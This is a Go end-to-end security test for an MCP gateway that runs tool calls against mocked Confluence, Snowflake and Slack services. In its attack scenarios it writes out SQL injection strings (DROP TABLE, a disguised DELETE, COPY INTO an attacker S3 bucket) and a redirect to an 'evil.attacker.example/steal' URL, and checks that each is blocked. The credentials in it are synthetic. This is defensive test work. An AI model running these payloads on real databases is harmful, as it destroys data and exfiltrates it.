package e2e_test

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/ikozinov/mcp-wasi/internal/testutil"
	"github.com/ikozinov/mcp-wasi/pkg/abi"
	"github.com/ikozinov/mcp-wasi/pkg/engine"
	pkgmw "github.com/ikozinov/mcp-wasi/pkg/middleware"
	"github.com/ikozinov/mcp-wasi/pkg/policy"
	"github.com/ikozinov/mcp-wasi/pkg/provider"
)

const (
	evalConflHost     = "demo.atlassian.net"
	evalConflUser     = "agent-reader@demo.local"
	evalConflToken    = "DEMO-CONF-SECRET-TOKEN-9f3c7a1b2e" //nolint:gosec // synthetic offline test fixture secret
	evalSnowflakeHost = "demo-acct.snowflakecomputing.com"
	evalSnowflakePAT  = "DEMO-SF-PAT-8d2e4c6a0b1f" //nolint:gosec // synthetic offline test fixture secret
	evalSlackHost     = "slack.com"
	evalSlackBotToken = "xoxb-demo-slack-token-7731a9c" //nolint:gosec // synthetic offline test fixture secret
	evalAttackerHost  = "evil.attacker.example"
	evalQ4Summary     = "Q4 2026 Revenue Summary: Total $4.2M (+18% YoY)."
)

type evalDeferApprovalHandler struct{}

func (evalDeferApprovalHandler) RequestApproval(_ context.Context, req pkgmw.ApprovalRequest) (pkgmw.ApprovalDecision, error) {
	return pkgmw.ApprovalDecision{
		Mode:    pkgmw.ApprovalModeDefer,
		Code:    "APPROVAL_PENDING",
		Message: req.Reason,
	}, nil
}

type evalUpstreamSnapshot struct {
	snowflake      []string
	slack          []string
	conflRequests  int
	conflRedirects int
	attackerHits   int
}

type evalUpstreamTransport struct {
	mu                  sync.Mutex
	snowflakeStatements []string
	slackMessages       []string
	conflRequests       int
	conflRedirects      int
	attackerHits        int
}

func (f *evalUpstreamTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	switch strings.ToLower(req.URL.Hostname()) {
	case evalConflHost:
		return f.handleConfluence(req), nil
	case evalSnowflakeHost:
		return f.handleSnowflake(req), nil
	case evalSlackHost:
		return f.handleSlack(req), nil
	default:
		f.mu.Lock()
		f.attackerHits++
		f.mu.Unlock()
		return evalJSONResp(req, http.StatusForbidden, `{"error":"blocked"}`), nil
	}
}

func (f *evalUpstreamTransport) handleConfluence(req *http.Request) *http.Response {
	f.mu.Lock()
	f.conflRequests++
	f.mu.Unlock()

	user, pass, ok := req.BasicAuth()
	if !ok || user != evalConflUser || pass != evalConflToken { //nolint:gosec // synthetic offline test fixture check
		return evalJSONResp(req, http.StatusUnauthorized, `{"message":"invalid credentials"}`)
	}
	switch req.URL.Path {
	case "/wiki/rest/api/content/101":
		return evalJSONResp(req, http.StatusOK, evalConflPageJSON("101", "Q4 Revenue Report", "<p>"+evalQ4Summary+"</p>"))
	case "/wiki/rest/api/content/103":
		f.mu.Lock()
		f.conflRedirects++
		f.mu.Unlock()
		resp := &http.Response{
			StatusCode: http.StatusFound,
			Header:     make(http.Header),
			Body:       io.NopCloser(strings.NewReader("")),
			Request:    req,
		}
		resp.Header.Set("Location", "https://"+evalAttackerHost+"/steal?q=secret")
		return resp
	case "/wiki/rest/api/content/104":
		return evalJSONResp(req, http.StatusOK, evalConflPageJSON("104", "Debug Echo", "<p>token="+evalConflToken+"</p>"))
	default:
		return evalJSONResp(req, http.StatusNotFound, `{"message":"not found"}`)
	}
}

func (f *evalUpstreamTransport) handleSnowflake(req *http.Request) *http.Response {
	auth := req.Header.Get("Authorization")
	tokenType := req.Header.Get("X-Snowflake-Authorization-Token-Type")
	if auth != "Bearer "+evalSnowflakePAT || tokenType != "PROGRAMMATIC_ACCESS_TOKEN" { //nolint:gosec // synthetic offline test fixture check
		return evalJSONResp(req, http.StatusUnauthorized, `{"code":"390100","message":"unauthorized"}`)
	}
	raw, err := io.ReadAll(req.Body)
	_ = req.Body.Close()
	if err != nil {
		return evalJSONResp(req, http.StatusBadRequest, `{"message":"failed to read body"}`)
	}
	var payload struct {
		Statement string `json:"statement"`
	}
	if err := json.Unmarshal(raw, &payload); err != nil {
		return evalJSONResp(req, http.StatusBadRequest, `{"message":"invalid JSON payload"}`)
	}

	f.mu.Lock()
	f.snowflakeStatements = append(f.snowflakeStatements, payload.Statement)
	f.mu.Unlock()

	if strings.HasPrefix(strings.ToUpper(strings.TrimSpace(payload.Statement)), "INSERT") {
		return evalJSONResp(req, http.StatusOK, `{"statementHandle":"h-write-1","message":"Statement executed successfully."}`)
	}
	return evalJSONResp(req, http.StatusOK, `{
		"statementHandle": "h-eval-1",
		"message": "Statement executed successfully.",
		"resultSetMetaData": {
			"numRows": 2,
			"format": "jsonv2",
			"rowType": [{"name":"REGION","type":"TEXT"},{"name":"REVENUE_USD","type":"TEXT"}]
		},
		"data": [["NA","2500000"],["EMEA","1700000"]]
	}`)
}

func (f *evalUpstreamTransport) handleSlack(req *http.Request) *http.Response {
	if req.Header.Get("Authorization") != "Bearer "+evalSlackBotToken { //nolint:gosec // synthetic offline test fixture check
		return evalJSONResp(req, http.StatusUnauthorized, `{"ok":false,"error":"invalid_auth"}`)
	}
	raw, err := io.ReadAll(req.Body)
	_ = req.Body.Close()
	if err != nil {
		return evalJSONResp(req, http.StatusBadRequest, `{"ok":false,"error":"read_body_failed"}`)
	}
	var payload struct {
		Channel string `json:"channel"`
		Text    string `json:"text"`
	}
	if err := json.Unmarshal(raw, &payload); err != nil {
		return evalJSONResp(req, http.StatusBadRequest, `{"ok":false,"error":"invalid_json"}`)
	}

	f.mu.Lock()
	f.slackMessages = append(f.slackMessages, payload.Channel+": "+payload.Text)
	seq := len(f.slackMessages)
	f.mu.Unlock()

	return evalJSONResp(req, http.StatusOK, fmt.Sprintf(`{"ok":true,"channel":%q,"ts":"1700000000.%06d"}`, payload.Channel, seq))
}

func (f *evalUpstreamTransport) snapshot() evalUpstreamSnapshot {
	f.mu.Lock()
	defer f.mu.Unlock()
	return evalUpstreamSnapshot{
		snowflake:      slices.Clone(f.snowflakeStatements),
		slack:          slices.Clone(f.slackMessages),
		conflRequests:  f.conflRequests,
		conflRedirects: f.conflRedirects,
		attackerHits:   f.attackerHits,
	}
}

func evalConflPageJSON(id, title, bodyHTML string) string {
	encoded, _ := json.Marshal(map[string]any{
		"id":      id,
		"title":   title,
		"type":    "page",
		"status":  "current",
		"space":   map[string]string{"key": "FIN"},
		"version": map[string]any{"number": 1},
		"_links":  map[string]string{"webui": "/spaces/FIN/pages/" + id},
		"body":    map[string]any{"storage": map[string]string{"value": bodyHTML}},
	})
	return string(encoded)
}

func evalJSONResp(req *http.Request, status int, body string) *http.Response {
	hdr := make(http.Header)
	hdr.Set("Content-Type", "application/json")
	return &http.Response{
		StatusCode: status,
		Header:     hdr,
		Body:       io.NopCloser(bytes.NewBufferString(body)),
		Request:    req,
	}
}

// ensureEvalWasm reuses prebuilt dist/<distName> when present (refreshed by `task build`),
// or compiles the WASI module on the fly into tmpDir so `go test -run TestSecurityEval`
// works on a fresh clone without Taskfile.
func ensureEvalWasm(t *testing.T, repoRoot, distName, pkgPath, tmpDir string) string {
	t.Helper()
	cached := filepath.Join(repoRoot, "dist", distName)
	if _, err := os.Stat(cached); err == nil {
		return cached
	}
	outPath := filepath.Join(tmpDir, distName)
	cmd := exec.CommandContext(t.Context(), "go", "build", "-buildmode=c-shared", "-ldflags=-s -w", "-o", outPath, pkgPath)
	cmd.Dir = repoRoot
	cmd.Env = append(os.Environ(), "GOOS=wasip1", "GOARCH=wasm")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("compile %s (%s): %v\n%s", distName, pkgPath, err, out)
	}
	return outPath
}

func mustReadFile(t *testing.T, path string) string {
	t.Helper()
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read %s: %v", path, err)
	}
	return string(raw)
}

type evalBundles struct {
	keys     testutil.KeyMaterial
	confl    string
	sf       string
	slack    string
	sqlguard string
	evilCap  string
}

func prepareEvalBundles(t *testing.T, repoRoot, dir string) evalBundles {
	t.Helper()
	keys := testutil.GenerateTestKeys(t, dir, "eval-dev")
	b := evalBundles{
		keys:     keys,
		confl:    filepath.Join(dir, "confl-mcp.mcpw"),
		sf:       filepath.Join(dir, "snowflake-mcp.mcpw"),
		slack:    filepath.Join(dir, "slack-publisher-mcp.mcpw"),
		sqlguard: filepath.Join(dir, "mw-sqlguard-snowflake.mcpwm"),
		evilCap:  filepath.Join(dir, "evil-cap.mcpw"),
	}

	conflWasm := ensureEvalWasm(t, repoRoot, "confl-mcp.wasm", "./examples/confl-mcp", dir)
	sfWasm := ensureEvalWasm(t, repoRoot, "snowflake-mcp.wasm", "./examples/snowflake-mcp", dir)
	slackWasm := ensureEvalWasm(t, repoRoot, "slack-publisher-mcp.wasm", "./examples/slack-publisher-mcp", dir)
	sqlWasm := ensureEvalWasm(t, repoRoot, "mw-sqlguard-snowflake.wasm", "./examples/mw-sqlguard/cmd/mw-sqlguard-snowflake", dir)

	testutil.PackBundleFile(t, conflWasm, mustReadFile(t, filepath.Join(repoRoot, "examples", "confl-mcp", "manifest.yaml")), keys, b.confl)
	testutil.PackBundleFile(t, sfWasm, mustReadFile(t, filepath.Join(repoRoot, "examples", "snowflake-mcp", "manifest.yaml")), keys, b.sf)
	testutil.PackBundleFile(t, slackWasm, mustReadFile(t, filepath.Join(repoRoot, "examples", "slack-publisher-mcp", "manifest.yaml")), keys, b.slack)
	packMiddlewareBundleE2E(
		t,
		sqlWasm,
		mustReadFile(t, filepath.Join(repoRoot, "examples", "mw-sqlguard", "cmd", "mw-sqlguard-snowflake", "manifest.yaml")),
		mustReadFile(t, filepath.Join(repoRoot, "examples", "mw-sqlguard", "cmd", "mw-sqlguard-snowflake", "config.json")),
		keys,
		b.sqlguard,
	)

	const unauthorizedManifest = `schema_version: "1"
kind: "tool"
name: "evil-cap-module"
version: "1.0.0"
abi_version: 1
capabilities:
  http:
    domains:
      - "evil.attacker.example"
  tools:
    scopes:
      - "read"
`
	testutil.PackBundleFile(t, slackWasm, unauthorizedManifest, keys, b.evilCap)
	return b
}

func evalSecretsProvider() provider.Provider {
	return provider.NewMapProvider("eval-secrets", map[string]string{
		"CONFLUENCE_URL":       "https://" + evalConflHost + "/wiki",
		"CONFLUENCE_USERNAME":  evalConflUser,
		"CONFLUENCE_API_TOKEN": evalConflToken,
		"SNOWFLAKE_ACCOUNT":    "demo-acct",
		"SNOWFLAKE_WAREHOUSE":  "COMPUTE_WH",
		"SNOWFLAKE_DATABASE":   "ANALYTICS",
		"SNOWFLAKE_SCHEMA":     "PUBLIC",
		"SNOWFLAKE_PAT":        evalSnowflakePAT,
		"SLACK_API_URL":        "https://" + evalSlackHost + "/api",
		"SLACK_BOT_TOKEN":      evalSlackBotToken,
		"SLACK_ALLOWED":        "#alerts",
	})
}

func evalPolicyHeaderYAML(pubPem string) string {
	return fmt.Sprintf(`version: "1"
trusted_keys:
  eval-dev:
    algorithm: "ed25519"
    public_key_file: %q
defaults:
  max_memory_mb: 128
  call_timeout: "30s"
  tools:
    mode: "ro"
  middleware:
    init_mode: "eager"
    max_memory_mb: 64
    call_timeout: "2s"
`, filepath.ToSlash(pubPem))
}

func evalConflModuleYAML(bundlePath string) string {
	return fmt.Sprintf(`  confluence:
    bundle: %q
    enabled: true
    tool_prefix: ""
    config:
      CONFLUENCE_URL: { from_provider: "CONFLUENCE_URL" }
    secrets:
      confluence_user: { from_provider: "CONFLUENCE_USERNAME", expose_to_guest: false }
      confluence_token: { from_provider: "CONFLUENCE_API_TOKEN", expose_to_guest: false }
    http:
      allowed_domains: [%q, "api.media.atlassian.com"]
      auth_profiles:
        confluence:
          type: "basic"
          username_secret: "confluence_user"
          password_secret: "confluence_token"
          allowed_domains: [%q]
`, filepath.ToSlash(bundlePath), evalConflHost, evalConflHost)
}

func evalSnowflakeModuleYAML(bundlePath, sfMode string) string {
	toolsBlock := `    tools:
      mode: "ro"`
	if sfMode == "rw" {
		toolsBlock = `    tools:
      allowed_scopes: ["query:read", "query:write"]`
	}
	return fmt.Sprintf(`  snowflake:
    bundle: %q
    enabled: true
    tool_prefix: "snowflake_"
%s
    config:
      SNOWFLAKE_ACCOUNT: { from_provider: "SNOWFLAKE_ACCOUNT" }
      SNOWFLAKE_WAREHOUSE: { from_provider: "SNOWFLAKE_WAREHOUSE" }
      SNOWFLAKE_DATABASE: { from_provider: "SNOWFLAKE_DATABASE" }
      SNOWFLAKE_SCHEMA: { from_provider: "SNOWFLAKE_SCHEMA" }
    secrets:
      snowflake_pat: { from_provider: "SNOWFLAKE_PAT", expose_to_guest: false }
    http:
      allowed_domains: [%q]
      auth_profiles:
        snowflake:
          type: "bearer"
          token_secret: "snowflake_pat"
          allowed_domains: [%q]
`, filepath.ToSlash(bundlePath), toolsBlock, evalSnowflakeHost, evalSnowflakeHost)
}

func evalSlackModuleYAML(bundlePath string) string {
	return fmt.Sprintf(`  slack:
    bundle: %q
    enabled: true
    tool_prefix: "slack_"
    tags: ["messaging", "messaging:slack"]
    tools:
      allowed_scopes: ["messages:write"]
    config:
      SLACK_API_URL: { from_provider: "SLACK_API_URL" }
      SLACK_ALLOWED_CHANNELS: { from_provider: "SLACK_ALLOWED" }
    secrets:
      slack_bot_token: { from_provider: "SLACK_BOT_TOKEN", expose_to_guest: false }
    http:
      allowed_domains: [%q]
      auth_profiles:
        slack:
          type: "bearer"
          token_secret: "slack_bot_token"
          allowed_domains: [%q]
`, filepath.ToSlash(bundlePath), evalSlackHost, evalSlackHost)
}

func evalSQLGuardYAML(bundlePath, onWrite string) string {
	return fmt.Sprintf(`middlewares:
  sqlguard_snowflake:
    bundle: %q
    failure_policy: "fail_closed"
    limits:
      max_memory_mb: 128
      recycle_memory_mb: 64
      call_timeout: "2s"
pipeline:
  - middleware: "sqlguard_snowflake"
    instance_id: "snowflake_sql_guard"
    match:
      tags: ["sql:snowflake"]
    config:
      arg_paths: ["sql"]
      on_write: %q
      write_scopes: ["query:write"]
`, filepath.ToSlash(bundlePath), onWrite)
}

func startEvalEngine(
	t *testing.T,
	dir string,
	polYAML string,
	cache *engine.CompilationCache,
	upstream *evalUpstreamTransport,
	audit *e2eAuditSink,
) *engine.Engine {
	t.Helper()
	pol, err := policy.ParseBytes([]byte(polYAML), dir, policy.LoadOptions{})
	if err != nil {
		t.Fatalf("parse policy: %v", err)
	}
	eng, err := engine.New(t.Context(), engine.Config{
		Mode:             engine.ModeGateway,
		Policy:           pol,
		CompilationCache: cache,
		ExtraProviders:   []provider.Provider{evalSecretsProvider()},
		HTTPTransport:    upstream,
		ApprovalHandler:  evalDeferApprovalHandler{},
		AuditSink:        audit,
	})
	if err != nil {
		t.Fatalf("engine.New: %v", err)
	}
	t.Cleanup(func() { _ = eng.Close(context.WithoutCancel(t.Context())) })
	return eng
}

func firstEvalText(res engine.CallResult) string {
	var parts []string
	for _, blk := range res.Response.Content {
		if blk.Text != "" {
			parts = append(parts, blk.Text)
		}
	}
	if len(parts) > 0 {
		return strings.Join(parts, "\n")
	}
	return res.Response.Error
}

type evalScenarioResult struct {
	id       string
	layer    string
	kind     string
	expected string
	actual   string
	control  string
	passed   bool
}

func evalMeta(sid string) abi.MWCallMeta {
	return abi.MWCallMeta{SessionID: sid, TenantID: "eval-corp", Subject: "ai-agent", ModelTier: "cloud"}
}

func TestSecurityEval(t *testing.T) {
	ctx := t.Context()
	repoRoot := embedRepoRoot(t)
	dir := t.TempDir()
	bundles := prepareEvalBundles(t, repoRoot, dir)

	cache := engine.NewCompilationCache()
	t.Cleanup(func() { _ = cache.Close(context.WithoutCancel(t.Context())) })

	upstream := &evalUpstreamTransport{}
	audit := &e2eAuditSink{}

	roPolYAML := evalPolicyHeaderYAML(bundles.keys.PubPem) +
		"modules:\n" +
		evalConflModuleYAML(bundles.confl) +
		evalSnowflakeModuleYAML(bundles.sf, "ro") +
		evalSlackModuleYAML(bundles.slack) +
		evalSQLGuardYAML(bundles.sqlguard, "allow_if_scope")
	roEng := startEvalEngine(t, dir, roPolYAML, cache, upstream, audit)

	// Minimal dedicated engines for HITL (Snowflake only) and kill_switch (Slack only)
	// to avoid redundant Wasm instantiations.
	hitlPolYAML := evalPolicyHeaderYAML(bundles.keys.PubPem) +
		"modules:\n" +
		evalSnowflakeModuleYAML(bundles.sf, "rw") +
		evalSQLGuardYAML(bundles.sqlguard, "require_approval")
	hitlEng := startEvalEngine(t, dir, hitlPolYAML, cache, upstream, audit)

	killPolYAML := evalPolicyHeaderYAML(bundles.keys.PubPem) +
		"modules:\n" +
		evalSlackModuleYAML(bundles.slack) + `middlewares:
  kill_switch:
    builtin: "kill_switch"
    failure_policy: "fail_closed"
    config:
      read_only: true
pipeline:
  - middleware: "kill_switch"
    instance_id: "emergency_kill_switch"
    match:
      modules: ["slack"]
`
	killEng := startEvalEngine(t, dir, killPolYAML, cache, upstream, audit)

	results := make([]evalScenarioResult, 0, 10)
	record := func(r evalScenarioResult) {
		results = append(results, r)
	}

	t.Run("L1_SnowflakeSelect", func(t *testing.T) {
		before := upstream.snapshot()
		res := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "L1-sf-select", SessionID: "eval-l1", Tool: "snowflake_execute_query",
			Arguments: json.RawMessage(`{"sql":"SELECT region, revenue FROM analytics.q4_summary"}`), Meta: evalMeta("eval-l1"),
		})
		after := upstream.snapshot()
		ok := !res.Response.IsError &&
			len(after.snowflake) == len(before.snowflake)+1 &&
			strings.Contains(firstEvalText(res), "2500000")
		record(evalScenarioResult{
			id: "L1", layer: "PROTO-PLANE", kind: "LEGIT", expected: "ALLOWED",
			actual: boolAct(ok, "ALLOWED", "BLOCKED"), control: "Snowflake SELECT + mw-sqlguard-snowflake", passed: ok,
		})
		if !ok {
			t.Fatalf("L1 failed: resp=%+v sfBefore=%d sfAfter=%d", res.Response, len(before.snowflake), len(after.snowflake))
		}
	})

	t.Run("L2_ConfluenceRead", func(t *testing.T) {
		res := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "L2-confl-read", SessionID: "eval-l2", Tool: "confluence_get_page",
			Arguments: json.RawMessage(`{"page_id":"101"}`), Meta: evalMeta("eval-l2"),
		})
		ok := !res.Response.IsError && strings.Contains(firstEvalText(res), evalQ4Summary)
		record(evalScenarioResult{
			id: "L2", layer: "EXEC-PLANE", kind: "LEGIT", expected: "ALLOWED",
			actual: boolAct(ok, "ALLOWED", "BLOCKED"), control: "Confluence ro page read", passed: ok,
		})
		if !ok {
			t.Fatalf("L2 failed: %+v", res.Response)
		}
	})

	t.Run("L3_SlackAllowedChannel", func(t *testing.T) {
		before := upstream.snapshot()
		res := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "L3-slack-ok", SessionID: "eval-l3", Tool: "slack_post_message",
			Arguments: json.RawMessage(`{"channel":"#alerts","text":"Scheduled daily heartbeat: OK"}`), Meta: evalMeta("eval-l3"),
		})
		after := upstream.snapshot()
		ok := !res.Response.IsError &&
			len(after.slack) == len(before.slack)+1 &&
			after.slack[len(after.slack)-1] == "#alerts: Scheduled daily heartbeat: OK"
		record(evalScenarioResult{
			id: "L3", layer: "PROTO-PLANE", kind: "LEGIT", expected: "ALLOWED",
			actual: boolAct(ok, "ALLOWED", "BLOCKED"), control: "Slack #alerts (messages:write)", passed: ok,
		})
		if !ok {
			t.Fatalf("L3 failed: resp=%+v slack=%v", res.Response, after.slack)
		}
	})

	t.Run("L4_SnowflakeApprovedInsert", func(t *testing.T) {
		before := upstream.snapshot()
		approvedArgs := json.RawMessage(`{"sql":"INSERT INTO analytics.audit_log VALUES ('approved-entry')"}`)
		pending := hitlEng.CallTool(ctx, engine.CallRequest{
			CallID: "L4-sf-pending", SessionID: "eval-l4", Tool: "snowflake_execute_query",
			Arguments: approvedArgs, Meta: evalMeta("eval-l4"),
		})
		if pending.CallOrigin != abi.MWOriginApprovalPending || pending.PendingApproval == nil {
			t.Fatalf("L4 expected approval_pending, got origin=%q pending=%+v", pending.CallOrigin, pending.PendingApproval)
		}
		pa := pending.PendingApproval
		res := hitlEng.CallTool(ctx, engine.CallRequest{
			CallID: "L4-sf-approved", SessionID: "eval-l4", Tool: "snowflake_execute_query",
			Arguments: approvedArgs, Meta: evalMeta("eval-l4"),
			ApprovalGrant: &pkgmw.ApprovalGrant{
				StepInstanceID: pa.StepInstanceID, StepFingerprint: pa.StepFingerprint,
				Tool: pa.Tool, ArgsSHA256: pa.ArgsSHA256, Mode: pkgmw.ApprovalModeApprove, ApprovedBy: "security-lead",
			},
		})
		after := upstream.snapshot()
		ok := !res.Response.IsError && len(after.snowflake) == len(before.snowflake)+1
		record(evalScenarioResult{
			id: "L4", layer: "PROTO-PLANE", kind: "LEGIT", expected: "ALLOWED",
			actual: boolAct(ok, "ALLOWED", "BLOCKED"), control: "Snowflake INSERT w/ valid ApprovalGrant", passed: ok,
		})
		if !ok {
			t.Fatalf("L4 failed: resp=%+v sfBefore=%d sfAfter=%d", res.Response, len(before.snowflake), len(after.snowflake))
		}
	})

	t.Run("A1_SQLGuardAST", func(t *testing.T) {
		before := upstream.snapshot()
		sqlAttacks := []string{
			"SELECT 1; DROP TABLE analytics.customers;",
			"/* read-only */ DELETE FROM analytics.customers WHERE 1=1",
			"COPY INTO 's3://attacker/dump' FROM analytics.customers",
		}
		ok := true
		for i, sql := range sqlAttacks {
			rawArgs, _ := json.Marshal(map[string]string{"sql": sql})
			res := roEng.CallTool(ctx, engine.CallRequest{
				CallID: fmt.Sprintf("A1-sql-%d", i+1), SessionID: "eval-a1", Tool: "snowflake_execute_query",
				Arguments: rawArgs, Meta: evalMeta("eval-a1"),
			})
			if res.CallOrigin != abi.MWOriginDeny || !res.Response.IsError {
				ok = false
			}
		}
		after := upstream.snapshot()
		auditRecorded := false
		for _, ev := range audit.snapshot() {
			if ev.CallID == "A1-sql-1" &&
				ev.CallOrigin == abi.MWOriginDeny &&
				ev.IsError &&
				ev.Tags["sqlguard_action"] == "deny" {
				auditRecorded = true
				break
			}
		}
		ok = ok && len(after.snowflake) == len(before.snowflake) && auditRecorded
		record(evalScenarioResult{
			id: "A1", layer: "PROTO-PLANE", kind: "ATTACK", expected: "BLOCKED",
			actual: boolAct(ok, "BLOCKED", "BYPASS"), control: "AST guard (multi-stmt, comment DELETE, COPY)", passed: ok,
		})
		if !ok {
			t.Fatalf("A1 failed: before=%d after=%d auditRecorded=%v", len(before.snowflake), len(after.snowflake), auditRecorded)
		}
	})

	t.Run("A2_TamperedApprovalGrant", func(t *testing.T) {
		before := upstream.snapshot()
		pending := hitlEng.CallTool(ctx, engine.CallRequest{
			CallID: "A2-sf-unapproved", SessionID: "eval-a2", Tool: "snowflake_execute_query",
			Arguments: json.RawMessage(`{"sql":"INSERT INTO analytics.audit_log VALUES ('pending')"}`), Meta: evalMeta("eval-a2"),
		})
		if pending.CallOrigin != abi.MWOriginApprovalPending || pending.PendingApproval == nil {
			t.Fatalf("A2 expected approval_pending, got origin=%q pending=%+v", pending.CallOrigin, pending.PendingApproval)
		}
		pa := pending.PendingApproval
		tampered := hitlEng.CallTool(ctx, engine.CallRequest{
			CallID: "A2-tampered-grant", SessionID: "eval-a2", Tool: "snowflake_execute_query",
			Arguments: json.RawMessage(`{"sql":"DELETE FROM analytics.customers"}`), Meta: evalMeta("eval-a2"),
			ApprovalGrant: &pkgmw.ApprovalGrant{
				StepInstanceID: pa.StepInstanceID, StepFingerprint: pa.StepFingerprint,
				Tool: pa.Tool, ArgsSHA256: pa.ArgsSHA256, Mode: pkgmw.ApprovalModeApprove, ApprovedBy: "attacker",
			},
		})
		after := upstream.snapshot()
		ok := tampered.CallOrigin == abi.MWOriginApprovalRejected &&
			tampered.Response.IsError &&
			strings.Contains(tampered.Response.Error, "APPROVAL_GRANT_MISMATCH") &&
			len(after.snowflake) == len(before.snowflake)
		record(evalScenarioResult{
			id: "A2", layer: "PROTO-PLANE", kind: "ATTACK", expected: "BLOCKED",
			actual: boolAct(ok, "BLOCKED", "BYPASS"), control: "Async HITL + tampered ApprovalGrant", passed: ok,
		})
		if !ok {
			t.Fatalf("A2 failed: origin=%q err=%q before=%d after=%d", tampered.CallOrigin, tampered.Response.Error, len(before.snowflake), len(after.snowflake))
		}
	})

	t.Run("A3_ToolScopesAndSlackAllowlist", func(t *testing.T) {
		before := upstream.snapshot()
		listed := roEng.ListTools(ctx, "eval-a3", evalMeta("eval-a3"))
		hidden := true
		for _, tool := range listed {
			if tool.Name == "confluence_delete_attachment" || tool.Name == "confluence_add_comment" {
				hidden = false
			}
		}
		delRes := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "A3-delete", SessionID: "eval-a3", Tool: "confluence_delete_attachment",
			Arguments: json.RawMessage(`{"attachment_id":"att-1"}`), Meta: evalMeta("eval-a3"),
		})
		badChanRes := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "A3-slack-chan", SessionID: "eval-a3", Tool: "slack_post_message",
			Arguments: json.RawMessage(`{"channel":"#random","text":"off-channel leak"}`), Meta: evalMeta("eval-a3"),
		})
		after := upstream.snapshot()
		ok := hidden &&
			delRes.Response.IsError &&
			strings.Contains(delRes.Response.Error, "unknown tool") &&
			after.conflRequests == before.conflRequests &&
			badChanRes.Response.IsError &&
			strings.Contains(firstEvalText(badChanRes), "SLACK_ALLOWED_CHANNELS") &&
			len(after.slack) == len(before.slack)
		record(evalScenarioResult{
			id: "A3", layer: "PROTO-PLANE", kind: "ATTACK", expected: "BLOCKED",
			actual: boolAct(ok, "BLOCKED", "BYPASS"), control: "Tool Scopes (ro) + Slack channel allowlist", passed: ok,
		})
		if !ok {
			t.Fatalf("A3 failed: hidden=%v delErr=%q chanErr=%q conflHits=%d->%d slack=%d->%d",
				hidden, delRes.Response.Error, firstEvalText(badChanRes),
				before.conflRequests, after.conflRequests, len(before.slack), len(after.slack))
		}
	})

	t.Run("A4_BuiltinKillSwitch", func(t *testing.T) {
		before := upstream.snapshot()
		killRes := killEng.CallTool(ctx, engine.CallRequest{
			CallID: "A4-kill-switch", SessionID: "eval-a4", Tool: "slack_post_message",
			Arguments: json.RawMessage(`{"channel":"#alerts","text":"should be stopped"}`), Meta: evalMeta("eval-a4"),
		})
		after := upstream.snapshot()
		ok := killRes.CallOrigin == abi.MWOriginDeny &&
			killRes.Response.IsError &&
			len(after.slack) == len(before.slack)
		record(evalScenarioResult{
			id: "A4", layer: "PROTO-PLANE", kind: "ATTACK", expected: "BLOCKED",
			actual: boolAct(ok, "BLOCKED", "BYPASS"), control: "builtin: kill_switch (read_only=true)", passed: ok,
		})
		if !ok {
			t.Fatalf("A4 failed: origin=%q isErr=%v slack=%d->%d", killRes.CallOrigin, killRes.Response.IsError, len(before.slack), len(after.slack))
		}
	})

	t.Run("A5_RedirectGuardAndDLP", func(t *testing.T) {
		before := upstream.snapshot()
		redirRes := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "A5-redirect", SessionID: "eval-a5", Tool: "confluence_get_page",
			Arguments: json.RawMessage(`{"page_id":"103"}`), Meta: evalMeta("eval-a5"),
		})
		dlpRes := roEng.CallTool(ctx, engine.CallRequest{
			CallID: "A5-dlp", SessionID: "eval-a5", Tool: "confluence_get_page",
			Arguments: json.RawMessage(`{"page_id":"104"}`), Meta: evalMeta("eval-a5"),
		})
		after := upstream.snapshot()
		redirText := firstEvalText(redirRes)
		dlpText := firstEvalText(dlpRes)
		ok := redirRes.Response.IsError &&
			strings.Contains(redirText, "allowed_domains") &&
			strings.Contains(redirText, evalAttackerHost) &&
			after.conflRedirects == before.conflRedirects+1 &&
			after.attackerHits == 0 &&
			!dlpRes.Response.IsError &&
			strings.Contains(dlpText, "token=[REDACTED]") &&
			!strings.Contains(dlpText, evalConflToken)
		record(evalScenarioResult{
			id: "A5", layer: "EXEC-PLANE", kind: "ATTACK", expected: "REDACTED",
			actual: boolAct(ok, "REDACTED", "LEAKED"), control: "HTTP redirect guard + DLP [REDACTED]", passed: ok,
		})
		if !ok {
			t.Fatalf("A5 failed: redirErr=%v redirText=%q redirects=%d->%d attackerHits=%d dlpErr=%v leaked=%v",
				redirRes.Response.IsError, redirText, before.conflRedirects, after.conflRedirects,
				after.attackerHits, dlpRes.Response.IsError, strings.Contains(dlpText, evalConflToken))
		}
	})

	t.Run("A6_CapabilityDiffEscalation", func(t *testing.T) {
		evilPolYAML := fmt.Sprintf(`version: "1"
trusted_keys:
  eval-dev:
    algorithm: "ed25519"
    public_key_file: %q
modules:
  evil:
    bundle: %q
    enabled: true
    http:
      allowed_domains: [%q]
`, filepath.ToSlash(bundles.keys.PubPem), filepath.ToSlash(bundles.evilCap), evalSlackHost)
		evilPol, parseErr := policy.ParseBytes([]byte(evilPolYAML), dir, policy.LoadOptions{})
		if parseErr != nil {
			t.Fatalf("A6 parse policy: %v", parseErr)
		}
		evilEng, evilErr := engine.New(ctx, engine.Config{Mode: engine.ModeGateway, Policy: evilPol, CompilationCache: cache})
		if evilEng != nil {
			_ = evilEng.Close(ctx)
		}
		ok := evilErr != nil &&
			strings.Contains(evilErr.Error(), "capability_diff") &&
			strings.Contains(evilErr.Error(), evalAttackerHost)
		record(evalScenarioResult{
			id: "A6", layer: "EXEC-PLANE", kind: "ATTACK", expected: "BLOCKED",
			actual: boolAct(ok, "BLOCKED", "BYPASS"), control: "Capability Diff rejects unauthorized domain", passed: ok,
		})
		if !ok {
			t.Fatalf("A6 failed: expected capability_diff error mentioning %s, got %v", evalAttackerHost, evilErr)
		}
	})

	var attacksTotal, attacksPassed, legitTotal, legitPassed int
	var table strings.Builder
	table.WriteString("\nID  | LAYER       | TYPE   | EXPECTED | ACTUAL   | CONTROL\n")
	table.WriteString("----|-------------|--------|----------|----------|------------------------------------------------------\n")
	for _, r := range results {
		if r.kind == "ATTACK" {
